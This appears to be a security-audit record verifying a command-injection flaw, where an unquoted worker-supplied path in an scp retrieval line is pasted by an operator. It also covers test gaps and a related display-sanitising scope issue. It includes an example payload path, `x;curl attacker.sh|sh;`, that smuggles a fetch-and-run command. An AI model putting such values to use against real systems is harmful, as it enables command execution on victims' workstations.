# Verified: step 7a — the artifact descriptor boundary

- Repo: PARE, `main`, HEAD `1e92f40` at dispatch. Reviewer: `reviewer` /
  `local/Qwen3.8-27B-UD-Q6_K`, 510-line RETURN, exit 0, ~1h30m.
  `carry_context.md` measured 1343 — correct.
- Outcome: **1 new finding, X7 [X][High]** — the first High the audit has added since
  the original X-class sweep — plus a **scope correction to X6**.

## The reviewer had no shell, so synthesis verified every link itself

Its dispatch notes state: "Shell access was denied earlier this session and that denial
is final; all measurement was done by read/grep/glob." Everything it reported was
source-derived. For a High-severity claim that is not good enough, so each hop below
was re-read against the repo by synthesis before filing.

Incidental corroboration: the reviewer independently counted **38** finding IDs. The
register held 39. That is the `D2` row whose ID cell read
`| D2 (FINALIZED by dispatch 52) |` — the malformed cell synthesis found and fixed the
same day while building `mkctx.py`. Two independent counts disagreeing is what exposed
it, the same way X6's wrong citations were exposed by two different wrong numbers.

## X7 [X][High] — verified hop by hop

| hop | verified |
|---|---|
| the splice | `pare/agent.py:907` is verbatim `content["retrieval"] = f"scp {descriptor['host']}:{descriptor['path']} ."`, and `shlex` is not imported anywhere in the file |
| the vector | `path` ALONE. `host` is daemon-substituted from `spec.artifact_host` (docstring `pare/agent.py:874`; `tests/test_publish_artifact_descriptor.py:45-46` records it as "the ONLY host the retrieval line may be built from") |
| metacharacters pass | `agent_core/workers/artifacts.py:166-169`, in capitals: "SHELL METACHARACTERS (`;`, `$`, backtick, `\|`, `&`) ARE DELIBERATELY ACCEPTED", because a blocklist "would leave the hole open while advertising it shut" |
| validation is only | absolute (`:247`), no C0/DEL (`:250-253`; `_CONTROL_RE` at `:73` = `[\x00-\x1f\x7f]`), no `..` (`:254-258`), `commonpath` containment (`:269-274`). None removes a `;` |
| publication | `pare/arcticbase.py:209-213` `publish_descriptor` → `kind="file"`, `json.dumps` |
| the operator pastes it | `specs/2026-09-06-arcticbase-artifacts-design.md:510-511` "v1 leaves transfer manual, with the workbench showing the command"; `plans/2026-10-06-artifact-wiring-p4.md:374-376` makes it an acceptance criterion — "the finding is READ ON THE KIOSK SCREEN ... with the retrieval line visible" |

A worker returning `path = "/mnt/<slug>/x;curl attacker.sh|sh;"` is wholly legal input.
The operator's local shell parses `scp host:/mnt/<slug>/x`, then `;`, then the injected
command, which runs as them.

### Why it was written this way — the part worth keeping

Both the validator (`artifacts.py:176-187`) and the design spec
(`2026-09-12-artifact-wiring-design.md:221-226`) argue at length that quoting is not
the answer: "Building an argv list and calling shlex.quote are NOT sufficient on their
own -- they protect the operator's LOCAL shell only", and they prescribe an SFTP-mode
transfer because legacy `scp -O` lets the REMOTE shell re-parse the path.

Both are correct, and the implementation followed them: default-mode `scp`, no `-O`, so
**the remote half genuinely is handled** (`artifacts.py:186-187`: "OpenSSH >= 9.0
defaults to SFTP, so the default path is safe").

It then applied no quoting at all. "Quoting protects the local shell only" says quoting
is INSUFFICIENT; neither document says it remains NECESSARY. The emphasis on the
subtler hazard displaced the obvious one.

This is a correction to the reviewer's framing as well as the code's: it wrote that
"the remote-shell half remains the operator's documented responsibility", when the
docs say the default transfer mode already settles the remote half. The finding is
cleaner than the reviewer stated — one open half, not two.

### The test cannot catch it

`tests/test_publish_artifact_descriptor.py:68` pins
`EXPECTED_RETRIEVAL = f"scp {DESCRIPTOR['host']}:{DESCRIPTOR['path']} ."` against
`/mnt/bench-store/dump.bin` (`:49`). `shlex.quote` is the identity on that string, so
the pin passes before AND after a correct fix, and a grep of `tests/` for `retrieval`
finds no test building the line from a metacharacter path. The reviewer found this and
it is the sharpest part of its report.

### Severity

**High.** Arbitrary command execution on the operator's workstation, from a
worker-controlled field, through the documented workflow. One human step — the paste —
which is the step the workflow exists to produce. The threat model is the one the
artifact validator was written for: a compromised or buggy worker.

## F2 — refuted as a finding, kept as X6's fix scope

The reviewer filed `[X][Low]` for bidi controls surviving the descriptor path into
operator-visible surfaces. Refuted: bidi survival above the `\x9f` ceiling is **X3**,
and unsanitised display sinks are **X6**. The reviewer itself correctly identified that
its TUI-transcript half was already X6 and declined to file it twice — good discipline.

The residue is real and is recorded as `X6-SCOPE`: `pare/commands/snapshot.py` and
`pare/commands/_snapshot_render.py` contain **no sanitiser call at all** (measured),
so fixing X6 at the TUI chokepoint (`pare/tui/app.py:744`) would leave the CLI
`/snapshot` table raw. X5 enumerates four commands; `/snapshot` is a fifth surface
neither X5 nor X6 covers.

## Ruled out

- Q-E (is `sha256` ever checked against fetched bytes?) — the reviewer reports not, and
  marks it source-derived. NOT re-verified by synthesis and NOT filed; it needs a
  dispatch that can execute. Carried to step 7c.
- The `SLUG_RE` unanchored observation (Q-C) is already the audit's known contrast with
  `pare/project_slug.py:38`; not re-filed.
